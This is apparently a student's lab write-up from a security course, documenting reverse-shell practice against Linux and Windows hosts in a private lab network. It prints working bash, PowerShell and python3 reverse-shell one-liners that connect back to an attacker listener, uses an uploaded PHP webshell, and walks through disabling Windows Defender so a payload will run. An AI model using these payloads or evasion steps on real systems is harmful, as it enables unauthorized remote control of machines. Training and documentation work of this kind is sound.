Table of Contents:
* Intro
  * [Overview and Goals](#overview-and-goals)
* Technical Content
  * [Bash Reverse Shell on Linux]
  * [Pippin Reverse Webshell](#pippin-reverse-webshell)
  * [Reverse Shell on Windows](#reverse-shell-on-windows)
  * [Reverse Shell Against a Linux Target](#reverse-shell-against-a-linux-target)
* Conclusion
  * [Troubleshooting](#troubleshooting)
  * [Reflection](#reflection)
***
#### Overview and Goals
I set out to practice reverse shells in Windows and using native tools.
***
#### Bash Reverse Shell on Linux
* I connected to a Rocky Linux host in my environment
* Then, I started on ncat session on my kali box on port 4449
  * `nc -nlvp 4449`
* Then, I used a native bash reverse shell on Rocky to connect back to the listener using the IP address and port
  *  `/bin/bash -i >& /dev/tcp/10.0.17.28/4449 0>&1`
* From here, I was able to interact with the Rocky host through the shell
  * <img width="601" height="354" alt="image" src="https://github.com/user-attachments/assets/d5b4f872-472c-42bf-9f96-fa42fe7a03e8" />
* The Wireshark capture showed the commands I used in plaintext in the TCP stream
  * <img width="620" height="401" alt="image" src="https://github.com/user-attachments/assets/6d450c16-5fbb-4f23-88b7-3503afb51e3d" />
***
#### Pippin Reverse Webshell
* Through my uploaded webshell on Pippin (http://10.0.5.25/uploads/webshell.php), I accessed my kali box
  * First I started a ncat session on my kali box on port 4449
    * `nc -nlvp 4449`
  * Next, I accessed by webshell using the link above and typed the following:
    * `/bin/bash -i >& /dev/tcp/10.0.17.28/4449 0>&1`
  * I can now run commands through nc
    * <img width="619" height="558" alt="image" src="https://github.com/user-attachments/assets/b112b449-fc41-4049-8847-06b1c239393e" />
***
#### Reverse Shell on Windows
* Accessing Windows via Chrome Remote Desktop > Kali > FreeRDP
  * [xfreerdp setup guide](https://github.com/rune-seregina/sec335-sp26/wiki/Mod-2-%E2%80%90-Port-Scanning#windows-ip-and-rdp-setup)
  * `xfreerdp3 v:/10.0.17.49 u:/champuser`
  * domain: cyber.local, enter password
* Turning off Windows Defender
  * Settings > Windows Security > Virus and Threat Protection > Manage Settings > Turn off all options
* cmd.exe
```
powershell -c "$client = New-Object System.Net.Sockets.TCPClient(‘10.0.17.28’,4449); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```
* Failed attempt before turning off Windows Defender
  * <img width="774" height="83" alt="image" src="https://github.com/user-attachments/assets/bd6a35a6-661c-449e-8598-b984fcd21d39" />
* Successful attempt after turning off Windows Defender
  * <img width="992" height="180" alt="image" src="https://github.com/user-attachments/assets/83014847-4211-40eb-b517-0859cffd7508" />
***
#### Reverse Shell Against a Linux Target
* I researched to find a python3 webshell and eventually found this link
  * https://github.com/nicholasaleks/reverse-shells?tab=readme-ov-file
* I followed a similar method to the Windows one to create a reverse webshell from the 10.0.5.21 target to my kali box
  * `nc -nlvp 4449`
  * (new terminal window): ssh peregrin.took@10.0.5.21 (known admin user)
```
python3 -c 'import socket,os,subprocess;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<10.0.17.28",4449));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'
```
* <img width="1004" height="471" alt="image" src="https://github.com/user-attachments/assets/2a3dab47-e092-457c-9634-beffa4f21868" />
***
#### Troubleshooting
Had to email cyber-admin about not being able to SSH to 10.0.17.200, which is currently missing from this GitHub page ;(
***
#### Reflection
This was a bit more confusing than the other module 8 activity as I'm not sure how exactly the python3 webshells work but it is cool.